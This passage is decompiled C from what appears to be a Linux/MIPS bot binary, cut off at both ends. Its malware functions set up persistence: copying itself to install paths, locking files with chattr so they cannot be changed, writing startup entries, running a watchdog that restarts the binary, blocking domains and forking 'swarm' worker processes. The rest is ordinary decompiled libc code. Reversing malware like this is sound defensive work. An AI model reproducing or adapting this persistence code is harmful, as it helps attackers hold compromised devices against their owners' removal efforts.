    sVar6 = snprintf((char *)asStack_5e0,700,PTR_DAT_0008ffd0 + -0x5558,acStack_25e0);
    unlock_immutable(acStack_324);
    puVar7 = (undefined1 *)open(acStack_324,0x301,0x1a4);
    if (-1 < (int)puVar7) {
      local_30 = puVar7;
      write((int)puVar7,asStack_5e0,sVar6);
      close((int)local_30);
    }
    run_cmd(PTR_DAT_0008ffd0 + -0x6d2c,PTR_DAT_0008ffd0 + -0x6d20,acStack_124);
    puVar1 = PTR_DAT_0008ffd0;
    iVar5 = ntk_mention(PTR_DAT_0008ffd0 + -0x68dc,acStack_25e0);
    if (iVar5 == 0) {
      unlock_immutable(puVar1 + -0x68dc);
      iVar5 = open(puVar1 + -0x68dc,0x109,0x1ed);
      if (-1 < iVar5) {
        sVar6 = snprintf((char *)asStack_5e0,0x200,PTR_DAT_0008ffd0 + -0x68cc,acStack_25e0);
        write(iVar5,asStack_5e0,sVar6);
        close(iVar5);
      }
      lock_immutable(puVar1 + -0x68dc);
    }
    puVar1 = PTR_DAT_0008ffd0;
    iVar5 = ntk_mention(PTR_DAT_0008ffd0 + -0x54b8,acStack_25e0);
    if (iVar5 == 0) {
      unlock_immutable(puVar1 + -0x54b8);
      iVar5 = open(puVar1 + -0x54b8,0x109,0x1a4);
      if (-1 < iVar5) {
        sVar6 = snprintf((char *)asStack_5e0,0x200,PTR_DAT_0008ffd0 + -0x54a8,acStack_25e0);
        write(iVar5,asStack_5e0,sVar6);
        close(iVar5);
      }
      lock_immutable(puVar1 + -0x54b8);
    }
    goto LAB_00039160;
  }
  goto LAB_00038de8;
  while( true ) {
    iVar5 = access(pcVar10,2);
    if (iVar5 != 0) goto LAB_000391c0;
    ntk_randstr_constprop_0(acStack_324);
    snprintf(acStack_25e0,0x1000,puVar2 + -0x5498,pcVar10,acStack_324);
    iVar5 = ntk_copy_file(acStack_15e0,acStack_25e0);
    puVar9 = puVar9 + 1;
    pcVar10 = acStack_25e0;
    if (iVar5 != 0) break;
LAB_00038d40:
    pcVar10 = (char *)*puVar9;
    if (pcVar10 == (char *)0x0) {
      return;
    }
    iVar5 = statvfs(pcVar10,asStack_5e0);
    if ((iVar5 == 0) && ((asStack_5e0[0].f_flag & 1) != 0)) {
LAB_000391c0:
      puVar9 = puVar9 + 1;
      goto LAB_00038d40;
    }
  }
LAB_00038de8:
  snprintf(PTR_DAT_00090148 + -0x6d94,0x1000,PTR_DAT_0008ffd0 + -0x5494,pcVar10);
LAB_00039160:
  _Var8 = getppid();
  ntk_carer(_Var8);
  return;
}

// ---- persist_install.part.0 @ 000391c8 ----

undefined4 persist_install_part_0(void)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  ssize_t sVar5;
  int iVar6;
  size_t sVar7;
  __pid_t _Var8;
  __pid_t _Var9;
  FILE *pFVar10;
  char *pcVar11;
  char *pcVar12;
  int *piVar13;
  char **ppcVar14;
  __pid_t *p_Var15;
  int iVar16;
  FILE *pFVar17;
  undefined *puVar18;
  char **__s;
  undefined4 *puVar19;
  uint in_stack_ffffdf1c;
  char *local_20d8 [1024];
  char acStack_10d8 [4096];
  undefined1 auStack_d8 [24];
  uint local_c0;
  FILE *local_38;
  code *local_34;
  char *local_30;
  int local_2c;
  
  puVar18 = PTR_DAT_00090148;
  __s = (char **)PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  sVar5 = readlink(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                   PTR_DAT_00090148 + -0x5d94,0xfff);
  if (0 < sVar5) {
    puVar18[sVar5 + -0x5d94] = 0;
  }
  puVar4 = PTR_DAT_00090148;
  pFVar17 = (FILE *)PTR_DAT_0008ffd0;
  snprintf(PTR_DAT_00090148 + -0x6d94,0x1000,PTR_DAT_0008ffd0 + -0x5494,puVar18 + -0x5d94);
  pcVar11 = (char *)0x0;
  iVar6 = open(PTR_PTR_0008ff24 + 0x7268,0);
  puVar2 = PTR_PTR_0008ff24;
  if (iVar6 != -1) {
    local_38 = (FILE *)(PTR_LAB_00090124 + -0x1a8c);
    local_34 = (code *)(PTR_LAB_00090124 + -0x19e4);
    piVar13 = (int *)PTR_g_install_candidates_0009018c;
    while (*piVar13 != 0) {
      lseek64(iVar6,(ulonglong)in_stack_ffffdf1c,(int)pcVar11);
      local_30 = (char *)*piVar13;
      sVar7 = strlen(local_30);
      if (sVar7 < 0x1000) {
        local_30 = (char *)memcpy(local_20d8,local_30,sVar7 + 1);
        pcVar11 = strrchr(local_30,0x2f);
        if ((pcVar11 != (char *)0x0) && (local_30 != pcVar11)) {
          *pcVar11 = '\0';
          iVar16 = __stat_time64(local_30,auStack_d8);
          if ((iVar16 != 0) || ((local_c0 & 0xf000) != 0x4000)) {
            mkdir(local_30,0x1ed);
          }
        }
      }
      (*(code *)local_38)(*piVar13);
      pcVar11 = (char *)0x301;
      iVar16 = open((char *)*piVar13,0x301,0x1ed);
      if (iVar16 == -1) {
LAB_00039474:
        piVar13 = piVar13 + 1;
      }
      else {
        while (pcVar11 = acStack_10d8, sVar5 = read(iVar6,acStack_10d8,0x1000), 0 < sVar5) {
          pcVar12 = (char *)0x0;
          local_2c = sVar5;
          do {
            pcVar11 = acStack_10d8 + (int)pcVar12;
            local_30 = pcVar12;
            sVar5 = write(iVar16,pcVar11,local_2c - (int)pcVar12);
            if (sVar5 < 1) {
              bVar1 = false;
              goto LAB_00039574;
            }
            pcVar12 = local_30 + sVar5;
          } while ((int)pcVar12 < local_2c);
        }
        bVar1 = true;
LAB_00039574:
        close(iVar16);
        if (!bVar1) goto LAB_00039474;
        if (*(int *)(puVar2 + 0x4c54) == 0) {
          *(int *)(puVar2 + 0x4c54) = *piVar13;
        }
        piVar13 = piVar13 + 1;
        (*local_34)();
      }
    }
    close(iVar6);
  }
  puVar2 = PTR_PTR_0008ff24;
  if (*(int *)(PTR_PTR_0008ff24 + 0x4c54) == 0) {
    *(undefined4 *)(PTR_PTR_0008ff24 + 0x4c54) = *(undefined4 *)PTR_g_install_candidates_0009018c;
  }
  nd_persist_install();
  nt_persist_init();
  puVar3 = PTR_PTR_0008ff24;
  if (*(int *)(puVar2 + 0x4c54) != 0) {
    snprintf(PTR_PTR_0008ff24 + 0x7160,0x100,(char *)((int)pFVar17 + -0x5494));
    pcVar11 = puVar3 + 0x7160;
    sVar7 = snprintf((char *)local_20d8,0x200,PTR_DAT_0008ffd0 + -0x5490,pcVar11,pcVar11);
    for (puVar19 = (undefined4 *)(PTR_PTR_0008ff24 + -0x718); (char *)*puVar19 != (char *)0x0;
        puVar19 = puVar19 + 1) {
      pFVar10 = (FILE *)open((char *)*puVar19,0x109,0x1a4);
      if (pFVar10 != (FILE *)0xffffffff) {
        local_38 = pFVar10;
        write((int)pFVar10,local_20d8,sVar7);
        close((int)local_38);
      }
    }
    local_20d8[3] = (char *)0x0;
    local_20d8[0] = PTR_DAT_0008ffd0 + -0x547c;
    local_20d8[1] = PTR_DAT_0008ffd0 + -0x5464;
    local_20d8[2] = PTR_DAT_0008ffd0 + -0x5468;
    ppcVar14 = local_20d8;
    do {
      puVar2 = PTR_DAT_0008ffd0;
      pFVar10 = (FILE *)*ppcVar14;
      if (pFVar10 == (FILE *)0x0) {
        iVar6 = access(PTR_DAT_0008ffd0 + -0x6fc0,1);
        pFVar10 = (FILE *)(puVar2 + -0x6fc0);
        if (iVar6 != 0) goto LAB_00039650;
        break;
      }
      local_38 = pFVar10;
      iVar6 = access((char *)pFVar10,1);
      ppcVar14 = ppcVar14 + 1;
      pFVar10 = local_38;
    } while (iVar6 != 0);
    do_chattr_bin_constprop_0(pFVar10);
LAB_00039650:
    if (puVar3[0x7160] != '\0') {
      _Var8 = getppid();
      _Var9 = fork();
      if ((_Var9 < 1) && (_Var9 != -1)) {
        setsid();
        prctl(0xf,PTR_DAT_0008ffd0 + -0x63dc);
        iVar6 = 0;
        do {
          iVar16 = iVar6 + 1;
          close(iVar6);
          iVar6 = iVar16;
        } while (iVar16 != 0x40);
        while( true ) {
          do {
            sleep(0x3c);
            iVar6 = kill(_Var8,0);
          } while (iVar6 == 0);
          iVar6 = access(puVar3 + 0x7160,1);
          iVar16 = 0;
          if (iVar6 != 0) goto LAB_00039778;
          _Var9 = fork();
          if (_Var9 == 0) break;
          if (0 < _Var9) {
            _Var8 = _Var9;
          }
        }
        local_20d8[1] = (undefined *)0x0;
        local_20d8[0] = pcVar11;
        execv(pcVar11,local_20d8);
        iVar16 = 1;
LAB_00039778:
        _exit(iVar16);
      }
    }
  }
  pFVar10 = fopen64(PTR_DAT_0008ffd0 + -0x5458,
                    PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3514);
  if (pFVar10 == (FILE *)0x0) goto LAB_000397f0;
  pcVar11 = PTR_DAT_0008ffd0 + -0x544c;
  piVar13 = (int *)PTR_g_block_domains_00090220;
  do {
    iVar6 = *piVar13;
    piVar13 = piVar13 + 1;
    if (iVar6 == 0) {
      fclose(pFVar10);
LAB_000397f0:
      iVar6 = *(int *)PTR_g_debug_mode_00090224;
      swarm_shm_init();
      piVar13 = (int *)PTR_DAT_00090148;
      p_Var15 = *(__pid_t **)(PTR_DAT_00090148 + -0x7d98);
      if (p_Var15 == (__pid_t *)0x0) {
LAB_0003998c:
        *(undefined4 *)(PTR_PTR_0008ff24 + 0x7260) = 1;
        return 1;
      }
      _Var8 = getpid();
      *p_Var15 = _Var8;
      pcVar11 = acStack_10d8;
      *(undefined4 *)(*(int *)((int)piVar13 + -0x7d98) + 0x1c) = 1;
      sVar5 = readlink((char *)(__s + -0xaa4),pcVar11,0xfff);
      __s = local_20d8;
      if (sVar5 < 1) goto LAB_0003998c;
      acStack_10d8[sVar5] = '\0';
      snprintf((char *)__s,0x1000,(char *)((int)&pFVar17[-0x8f]._offset + 4),puVar18 + -0x5d94);
      iVar16 = access((char *)__s,1);
      if (iVar16 != 0) {
        pcVar12 = pcVar11;
        if (puVar4[-0x6d94] != '\0') {
          pcVar12 = puVar4 + -0x6d94;
        }
        snprintf((char *)__s,0x1000,(char *)((int)&pFVar17[-0x8f]._offset + 4),pcVar12);
      }
      pFVar17 = (FILE *)0x0;
      puVar18 = (undefined *)0x6;
      while (_Var8 = fork(), _Var8 != 0) {
        if (0 < _Var8) {
          *(__pid_t *)(*(int *)((int)piVar13 + -0x7d98) + (int)pFVar17 * 4 + 4) = _Var8;
        }
        pFVar17 = (FILE *)((int)&pFVar17->_flags + 1);
        if (pFVar17 == (FILE *)0x6) {
          if (iVar6 != 0) {
            fprintf(*(FILE **)PTR_stderr_000901c4,PTR_DAT_0008ffd0 + -0x5430,6,iVar6);
          }
          goto LAB_0003998c;
        }
      }
      pFVar10 = pFVar17;
      swarm_child_loop(pFVar17,pcVar11,__s);
    }
    local_38 = pFVar10;
    fprintf(pFVar10,pcVar11,iVar6);
    pFVar10 = local_38;
  } while( true );
}

// ---- persist_install @ 000399cc ----

undefined4 persist_install(void)

{
  int iVar1;
  undefined4 uVar2;
  statvfs64 sStack_68;
  
  iVar1 = get_self_path();
  if ((iVar1 == 0) ||
     ((iVar1 = statvfs(PTR_DAT_0008ffd0 + -0x5410,&sStack_68), iVar1 == 0 &&
      ((sStack_68.f_flag & 1) != 0)))) {
    uVar2 = 0;
  }
  else {
    uVar2 = persist_install_part_0();
  }
  return uVar2;
}

// ---- persist_verify_health @ 00039a64 ----

void persist_verify_health(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = get_self_path();
  puVar2 = (undefined4 *)PTR_g_install_candidates_0009018c;
  while( true ) {
    if (iVar1 == 0) {
      return;
    }
    if ((char *)*puVar2 == (char *)0x0) break;
    iVar1 = access((char *)*puVar2,0);
    puVar2 = puVar2 + 1;
  }
  persist_install();
  return;
}

// ---- persist_init @ 00039af8 ----

undefined4 persist_init(void)

{
  undefined4 uVar1;
  
  if (*(int *)(PTR_PTR_0008ff24 + 0x7260) == 0) {
    uVar1 = persist_install();
    return uVar1;
  }
  persist_verify_health();
  return 1;
}

// ---- __lshrdi3 @ 00041890 ----

DItype __lshrdi3(DItype u,shift_count_type b)

{
  uint uVar1;
  uint in_a1;
  uint in_a2;
  
  if (in_a2 != 0) {
    if ((int)(0x20 - in_a2) < 1) {
      return (DItype)((uint)b >> (in_a2 & 0x1f));
    }
    uVar1 = b << (0x20 - in_a2 & 0x1f);
    b = (uint)b >> (in_a2 & 0x1f);
    in_a1 = in_a1 >> (in_a2 & 0x1f) | uVar1;
  }
  return CONCAT44(b,in_a1);
}

// ---- __moddi3 @ 000418e0 ----

DItype __moddi3(DItype u,DItype v)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint in_a0;
  uint uVar5;
  uint in_a1;
  uint in_a2;
  int iVar6;
  uint uVar7;
  uint in_a3;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  
  if ((int)in_a0 < 0) {
    in_a0 = -(uint)(in_a1 != 0) - in_a0;
    in_a1 = -in_a1;
    iVar9 = -1;
  }
  else {
    iVar9 = 0;
  }
  if ((int)in_a2 < 0) {
    in_a2 = -(uint)(in_a3 != 0) - in_a2;
    in_a3 = -in_a3;
  }
  if (in_a2 != 0) {
    uVar4 = in_a1;
    if (in_a2 <= in_a0) {
      if (in_a2 < 0x10000) {
        iVar6 = (in_a2 < 0x100 ^ 1) * 8;
        uVar7 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
      }
      else {
        iVar6 = 0x10;
        if (0xffffff < in_a2) {
          iVar6 = 0x18;
        }
        uVar7 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
      }
      if (uVar7 == 0x20) {
        if ((in_a2 < in_a0) || (in_a3 <= in_a1)) {
          uVar4 = in_a1 - in_a3;
          in_a0 = (in_a0 - in_a2) - (uint)(in_a1 < uVar4);
        }
      }
      else {
        uVar12 = 0x20 - uVar7;
        uVar2 = in_a3 >> (uVar7 & 0x1f) | in_a2 << (uVar12 & 0x1f);
        uVar11 = uVar2 >> 0x10;
        uVar4 = in_a0 >> (uVar7 & 0x1f);
        uVar13 = uVar4 / uVar11;
        if (uVar11 == 0) {
          trap(0x1c00);
        }
        uVar5 = in_a1 >> (uVar7 & 0x1f) | in_a0 << (uVar12 & 0x1f);
        uVar10 = in_a1 << (uVar12 & 0x1f);
        uVar3 = uVar4 % uVar11 << 0x10 | uVar5 >> 0x10;
        uVar14 = (uVar2 & 0xffff) * uVar13;
        uVar8 = in_a3 << (uVar12 & 0x1f);
        uVar4 = uVar13;
        if (uVar3 < uVar14) {
          uVar3 = uVar3 + uVar2;
          uVar4 = uVar13 - 1;
          if ((uVar2 <= uVar3) && (uVar3 < uVar14)) {
            uVar4 = uVar13 - 2;
            uVar3 = uVar3 + uVar2;
          }
        }
        uVar13 = (uVar3 - uVar14) / uVar11;
        if (uVar11 == 0) {
          trap(0x1c00);
        }
        uVar3 = (uVar3 - uVar14) % uVar11 << 0x10 | uVar5 & 0xffff;
        uVar5 = (uVar2 & 0xffff) * uVar13;
        uVar11 = uVar13;
        if (uVar3 < uVar5) {
          uVar3 = uVar3 + uVar2;
          uVar11 = uVar13 - 1;
          if ((uVar2 <= uVar3) && (uVar3 < uVar5)) {
            uVar11 = uVar13 - 2;
            uVar3 = uVar3 + uVar2;
          }
        }
        lVar1 = (ulonglong)(uVar4 << 0x10 | uVar11) * (ulonglong)uVar8;
        uVar11 = (uint)lVar1;
        uVar4 = (uint)((ulonglong)lVar1 >> 0x20);
        uVar3 = uVar3 - uVar5;
        if ((uVar3 < uVar4) || ((uVar3 == uVar4 && (uVar10 < uVar11)))) {
          uVar8 = uVar11 - uVar8;
          lVar1 = CONCAT44((uVar4 - uVar2) - (uint)(uVar11 < uVar8),uVar8);
        }
        uVar2 = uVar10 - (int)lVar1;
        uVar4 = (uVar3 - (int)((ulonglong)lVar1 >> 0x20)) - (uint)(uVar10 < uVar2);
        in_a0 = uVar4 >> (uVar12 & 0x1f);
        uVar4 = uVar4 << (uVar7 & 0x1f) | uVar2 >> (uVar12 & 0x1f);
      }
    }
    goto LAB_00041a54;
  }
  if (in_a0 < in_a3) {
    if (in_a3 < 0x10000) {
      iVar6 = (in_a3 < 0x100 ^ 1) << 3;
    }
    else if (in_a3 < 0x1000000) {
      iVar6 = 0x10;
    }
    else {
      iVar6 = 0x18;
    }
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    uVar7 = 0x20 - uVar4;
    if (uVar4 != 0x20) {
      in_a3 = in_a3 << (uVar7 & 0x1f);
      in_a0 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar7 & 0x1f);
      in_a1 = in_a1 << (uVar7 & 0x1f);
    }
    uVar4 = in_a3 >> 0x10;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar2 = in_a0 % uVar4 << 0x10 | in_a1 >> 0x10;
    uVar12 = (in_a0 / uVar4) * (in_a3 & 0xffff);
    if (uVar2 < uVar12) {
      uVar2 = uVar2 + in_a3;
      if ((in_a3 <= uVar2) && (uVar2 < uVar12)) {
        uVar2 = uVar2 + in_a3;
      }
    }
    uVar11 = (uVar2 - uVar12) % uVar4;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar13 = ((uVar2 - uVar12) / uVar4) * (in_a3 & 0xffff);
  }
  else {
    if (in_a3 == 0) {
      in_a3 = 1 / 0;
      trap(0x1c00);
    }
    if (in_a3 < 0x10000) {
      iVar6 = (in_a3 < 0x100 ^ 1) * 8;
      uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
      uVar7 = 0x20 - uVar4;
      if (uVar4 != 0x20) goto LAB_00041c08;
LAB_00041b48:
      uVar4 = in_a0 - in_a3;
      uVar12 = in_a3 >> 0x10;
      uVar13 = in_a3 & 0xffff;
    }
    else {
      iVar6 = 0x10;
      if (0xffffff < in_a3) {
        iVar6 = 0x18;
      }
      uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
      uVar7 = 0x20 - uVar4;
      if (uVar4 == 0x20) goto LAB_00041b48;
LAB_00041c08:
      in_a3 = in_a3 << (uVar7 & 0x1f);
      uVar2 = in_a0 >> (uVar4 & 0x1f);
      uVar12 = in_a3 >> 0x10;
      if (uVar12 == 0) {
        trap(0x1c00);
      }
      uVar4 = in_a1 >> (uVar4 & 0x1f);
      uVar13 = in_a3 & 0xffff;
      in_a1 = in_a1 << (uVar7 & 0x1f);
      uVar4 = uVar4 | in_a0 << (uVar7 & 0x1f);
      uVar11 = uVar2 % uVar12 << 0x10 | uVar4 >> 0x10;
      uVar2 = (uVar2 / uVar12) * uVar13;
      if (uVar11 < uVar2) {
        uVar11 = uVar11 + in_a3;
        if ((in_a3 <= uVar11) && (uVar11 < uVar2)) {
          uVar11 = uVar11 + in_a3;
        }
      }
      if (uVar12 == 0) {
        trap(0x1c00);
      }
      uVar4 = (uVar11 - uVar2) % uVar12 << 0x10 | uVar4 & 0xffff;
      uVar2 = ((uVar11 - uVar2) / uVar12) * uVar13;
      if (uVar4 < uVar2) {
        uVar4 = uVar4 + in_a3;
        if ((in_a3 <= uVar4) && (uVar4 < uVar2)) {
          uVar4 = uVar4 + in_a3;
        }
      }
      uVar4 = uVar4 - uVar2;
    }
    if (uVar12 == 0) {
      trap(0x1c00);
    }
    uVar2 = uVar4 % uVar12 << 0x10 | in_a1 >> 0x10;
    uVar4 = (uVar4 / uVar12) * uVar13;
    if (uVar2 < uVar4) {
      uVar2 = uVar2 + in_a3;
      if ((in_a3 <= uVar2) && (uVar2 < uVar4)) {
        uVar2 = uVar2 + in_a3;
      }
    }
    uVar11 = (uVar2 - uVar4) % uVar12;
    if (uVar12 == 0) {
      trap(0x1c00);
    }
    uVar13 = ((uVar2 - uVar4) / uVar12) * uVar13;
  }
  uVar4 = uVar11 << 0x10 | in_a1 & 0xffff;
  if (((uVar4 < uVar13) && (uVar4 = uVar4 + in_a3, in_a3 <= uVar4)) && (uVar4 < uVar13)) {
    uVar4 = uVar4 + in_a3;
  }
  in_a0 = 0;
  uVar4 = uVar4 - uVar13 >> (uVar7 & 0x1f);
LAB_00041a54:
  if (iVar9 != 0) {
    in_a0 = -(uint)(uVar4 != 0) - in_a0;
    uVar4 = -uVar4;
  }
  return CONCAT44(in_a0,uVar4);
}

// ---- sysconf @ 00041e80 ----
long sysconf(int __name)

{
  __rlimit_resource_t _Var1;
  int *piVar2;
  long lVar3;
  uint uVar4;
  rlimit local_140 [39];
  
  if (((uint)__name < 0xf9) &&
     (_Var1 = (__rlimit_resource_t)*(short *)(PTR_DAT_0008ffd0 + __name * 2 + -0x3554),
     _Var1 != RLIMIT_CPU)) {
    if (-2 < (int)_Var1) {
      return _Var1;
    }
    if (-0x101 < (int)_Var1) {
      uVar4 = _Var1 - RLIMIT_FSIZE & 0xff;
      if (10 < uVar4) {
        return _Var1;
      }
      lVar3 = (*(code *)(self_path + *(int *)(PTR_DAT_0008ffd0 + uVar4 * 4 + -0x3580) + 0xbe8))();
      return lVar3;
    }
    getrlimit64(_Var1 & 0x3fff,local_140);
    if ((local_140[0].rlim_cur != 0xffffffff) || (local_140[0].rlim_max != 0xffffffff)) {
      if ((local_140[0].rlim_cur == 0) && (local_140[0].rlim_max < 0x80000000)) {
        return local_140[0].rlim_max;
      }
      return 0x7fffffff;
    }
  }
  else {
    piVar2 = __errno_location();
    *piVar2 = 0x16;
  }
  return -1;
}

// ---- closedir @ 000420c8 ----

int closedir(DIR *__dirp)

{
  int iVar1;
  
  iVar1 = close(*(int *)(__dirp + 8));
  free(__dirp);
  return iVar1;
}

// ---- opendir @ 00042124 ----

DIR * opendir(char *__name)

{
  int iVar1;
  DIR *pDVar2;
  
  iVar1 = open(__name,0x90000);
  pDVar2 = (DIR *)0x0;
  if (-1 < iVar1) {
    pDVar2 = (DIR *)calloc(1,0x818);
    if (pDVar2 == (DIR *)0x0) {
      syscall(0);
    }
    else {
      *(int *)(pDVar2 + 8) = iVar1;
    }
  }
  return pDVar2;
}

// ---- readdir64 @ 0004219c ----
dirent64 * readdir64(DIR *__dirp)

{
  __off64_t _Var1;
  int *piVar2;
  dirent64 *pdVar3;
  undefined4 uVar4;
  int in_a3;
  
  if (*(int *)(__dirp + 0x10) <= *(int *)(__dirp + 0xc)) {
    syscall(0);
    if (in_a3 != 0) {
      piVar2 = __errno_location();
      *piVar2 = 0x107b;
      return (dirent64 *)0x0;
    }
    *(undefined4 *)(__dirp + 0x10) = 0x107b;
    *(undefined4 *)(__dirp + 0xc) = 0;
  }
  pdVar3 = (dirent64 *)(__dirp + *(int *)(__dirp + 0xc) + 0x18);
  _Var1 = pdVar3->d_off;
  uVar4 = *(undefined4 *)&pdVar3->d_off;
  *(uint *)(__dirp + 0xc) = (uint)pdVar3->d_reclen + *(int *)(__dirp + 0xc);
  *(int *)(__dirp + 4) = (int)_Var1;
  *(undefined4 *)__dirp = uVar4;
  return pdVar3;
}

// ---- dummy1 @ 00042278 ----

void dummy1(void)

{
  return;
}

// ---- __init_libc @ 00042280 ----
void __init_libc(int param_1,char *param_2,undefined4 param_3,int param_4)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined1 *in_zero;
  undefined4 *puVar3;
  int iVar4;
  uint *puVar5;
  int iVar6;
  uint uVar7;
  char cVar8;
  char *pcVar9;
  undefined1 auStack_c0 [24];
  undefined4 local_a8;
  int local_94;
  int local_90;
  int local_8c;
  int local_88;
  undefined4 local_80;
  int local_64;
  undefined4 local_5c;
  char *local_44;
  int local_40;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  undefined4 uStack_10;
  
  puVar3 = (undefined4 *)memset(auStack_c0,0,0x98);
  iVar6 = 0;
  *(int *)PTR_environ_000906a8 = param_1;
  puVar1 = PTR___libc_00090698;
  do {
    iVar4 = iVar6 * 4;
    iVar6 = iVar6 + 1;
  } while (*(int *)(param_1 + iVar4) != 0);
  puVar5 = (uint *)(param_1 + iVar4 + 4);
  *(uint **)(PTR___libc_00090698 + 8) = puVar5;
  do {
    uVar7 = *puVar5;
    cVar8 = uVar7 < 0x26;
    if (uVar7 == 0) {
      *(undefined4 *)PTR___hwcap_000906ac = local_80;
      if (local_40 != 0) {
        *(int *)PTR___sysinfo_000906b0 = local_40;
      }
      *(undefined4 *)(puVar1 + 0x1c) = local_a8;
      puVar2 = PTR_program_invocation_short_name_000906b8;
      if ((param_2 == (char *)0x0) && (param_2 = local_44, local_44 == (char *)0x0)) {
        param_2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2648;
      }
      *(char **)PTR_program_invocation_name_000906b4 = param_2;
      *(char **)puVar2 = param_2;
      pcVar9 = param_2;
      while( true ) {
        param_2 = pcVar9 + 1;
        cVar8 = *pcVar9;
        if (cVar8 == '\0') break;
        pcVar9 = param_2;
        if (cVar8 == '/') {
          *(char **)puVar2 = param_2;
        }
      }
      static_init_tls();
      dummy1(local_5c);
      if (((local_94 == local_90) && (local_8c == local_88)) && (local_64 == 0)) {
        return;
      }
      local_20 = 1;
      local_28 = 0;
      local_24 = 0;
      local_1c = 0;
      local_14 = 0;
      local_18 = 2;
      puVar3 = &local_28;
      syscall(0);
      if (param_4 == 0) {
        puVar3 = &local_28;
        do {
          if ((*(ushort *)((int)puVar3 + 6) & 0x20) != 0) {
            syscall(0);
          }
          puVar3 = puVar3 + 2;
        } while (&uStack_10 != puVar3);
        puVar1[2] = 1;
        return;
      }
      cVar8 = '\x03';
      uVar7 = 2;
      puVar5 = (uint *)0x105c;
      *in_zero = 0;
      trap(0);
    }
    if (cVar8 != '\0') {
      puVar3[uVar7] = puVar5[1];
    }
    puVar5 = puVar5 + 2;
  } while( true );
}

// ---- libc_start_init @ 000424d0 ----

void libc_start_init(void)

{
  undefined *puVar1;
  undefined4 *puVar2;
  
  (*(code *)PTR__init_0008fe70)();
  puVar1 = PTR___do_global_dtors_aux_fini_array_entry_0008fe78;
  for (puVar2 = (undefined4 *)PTR___frame_dummy_init_array_entry_000906c4; puVar2 < puVar1;
      puVar2 = puVar2 + 1) {
    (*(code *)*puVar2)();
  }
  return;
}

// ---- libc_start_main_stage2 @ 00042548 ----

void libc_start_main_stage2(code *param_1,int param_2,int param_3)

{
  undefined4 uVar1;
  
  libc_start_init();
  uVar1 = (*param_1)(param_2,param_3,param_3 + (param_2 + 1) * 4);
  (*(code *)PTR_exit_000906cc)(uVar1);
  return;
}

// ---- __libc_start_main @ 000425bc ----

void __libc_start_main(undefined4 param_1,int param_2,undefined4 *param_3)

{
  __init_libc(param_3 + param_2 + 1,*param_3);
  (*(code *)(PTR_LAB_00090228 + 0x2548))(param_1,param_2,param_3);
  return;
}

// ---- getenv @ 00042634 ----

char * getenv(char *__name)

{
  char *pcVar1;
  int iVar2;
  int *piVar3;
  size_t __n;
  
  pcVar1 = strchrnul(__name,0x3d);
  __n = (int)pcVar1 - (int)__name;
  if (pcVar1 != __name) {
    if (*pcVar1 != '\0') {
      return (char *)0x0;
    }
    piVar3 = *(int **)PTR_environ_000906a8;
    if (piVar3 != (int *)0x0) {
      while ((char *)*piVar3 != (char *)0x0) {
        iVar2 = strncmp(__name,(char *)*piVar3,__n);
        if (iVar2 == 0) {
          iVar2 = *piVar3;
          piVar3 = piVar3 + 1;
          if (*(char *)(iVar2 + __n) == '=') {
            return (char *)(iVar2 + __n + 1);
          }
        }
        else {
          piVar3 = piVar3 + 1;
        }
      }
    }
  }
  return (char *)0x0;
}

// ---- __errno_location @ 0004271c ----
int * __errno_location(void)

{
  int iVar1;
  undefined4 in_HW_ULR;
  
  iVar1 = getHWRegister(in_HW_ULR);
  return (int *)(iVar1 + -0x705c);
}

// ---- dummy @ 00042728 ----

void dummy(void)

{
  return;
}

// ---- libc_exit_fini @ 00042730 ----

void libc_exit_fini(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = PTR___do_global_dtors_aux_fini_array_entry_0008fe78;
  for (puVar2 = PTR_pub_dns_0_0008fe7c; puVar1 < puVar2; puVar2 = puVar2 + -4) {
    (**(code **)(puVar2 + -4))();
  }
  _fini();
  return;
}

// ---- __syscall3.constprop.0 @ 0004279c ----

undefined4 __syscall3_constprop_0(void)

{
  undefined4 uVar1;
  int in_a3;
  
  uVar1 = 0x107c;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffef84;
  }
  return uVar1;
}

// ---- fcntl @ 000427c0 ----

int fcntl(int __fd,int __cmd,...)

{
  int iVar1;
  uint in_a2;
  undefined4 in_a3;
  uint local_res8;
  undefined4 local_resc;
  int local_28;
  int local_24;
  uint *local_20;
  
  local_20 = &local_res8;
  local_res8 = in_a2;
  local_resc = in_a3;
  if (__cmd == 4) {
    in_a2 = in_a2 | 0x2000;
    goto LAB_00042810;
  }
  if (__cmd == 0x23) {
    __syscall_cp(0x107c,__fd,0x23,in_a2,0,0,0);
    goto LAB_0004293c;
  }
  if (__cmd == 0x17) {
    iVar1 = __syscall3_constprop_0(__fd,0x10,&local_28);
    if (iVar1 == -0x16) {
      iVar1 = __syscall3_constprop_0();
      return iVar1;
    }
    if (iVar1 == 0) {
      if (local_28 != 2) {
        return local_24;
      }
      return -local_24;
    }
    goto LAB_0004293c;
  }
  if (__cmd == 0x406) {
    iVar1 = __syscall3_constprop_0();
    if (iVar1 == -0x16) {
      iVar1 = __syscall3_constprop_0();
      if (iVar1 == -0x16) {
        iVar1 = __syscall3_constprop_0();
        if (-1 < iVar1) {
          __syscall3_constprop_0(iVar1,2,1);
        }
      }
